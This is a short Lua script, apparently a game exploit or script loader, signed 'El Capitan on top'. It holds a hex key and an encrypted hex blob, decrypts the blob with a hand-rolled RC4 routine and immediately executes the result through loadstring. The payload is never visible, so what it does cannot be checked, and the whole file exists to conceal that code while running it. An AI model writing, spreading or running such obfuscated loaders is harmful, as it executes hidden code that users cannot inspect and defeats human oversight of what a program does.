--[[ ⚓ El Capitan on top ]]
local k="07fceff386b265b16f292ec25cb7035e459f7a992a8c2fbae17d98b8af428197"
local d="0103e41a6280ad48b6b1b0010126eb2289e67ccacbc20ab387bb433d07abb72f8d43d5c458481c90e8d8a9ec4fd2c3c4e35f4e7b9228034aebfffb3397ae79c0b29f6f8c42899d5f02d187cc95e186aac6c69f53fc9ae4e2d5d20dd42b6362ed6a64885bcbddd3016860e1cff9fb990b1cfb95289e3cba8a82105eda62c3ad59113da03557ad86c0461db334b17f5446922a292ec026ab1a8f92111c611f5ac350b5b43433365c1f14e80257ec1fa6b185653693a7586a4fea24eda2cbac66c50866bd7684ff3061a0d72990e4a0d3b168f4a8785d58ffc8431f5eedd9b9994f30daa2ff6248ed3dd7e14552e8ceed800592d47cce3dd7f275be5e4895cfd9b8bf27cbd364102ef925ca6f26cf329656d5d60f392072796274c3c55123e25f648c36ae186487d3d6447f2dd8f852e121685d"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
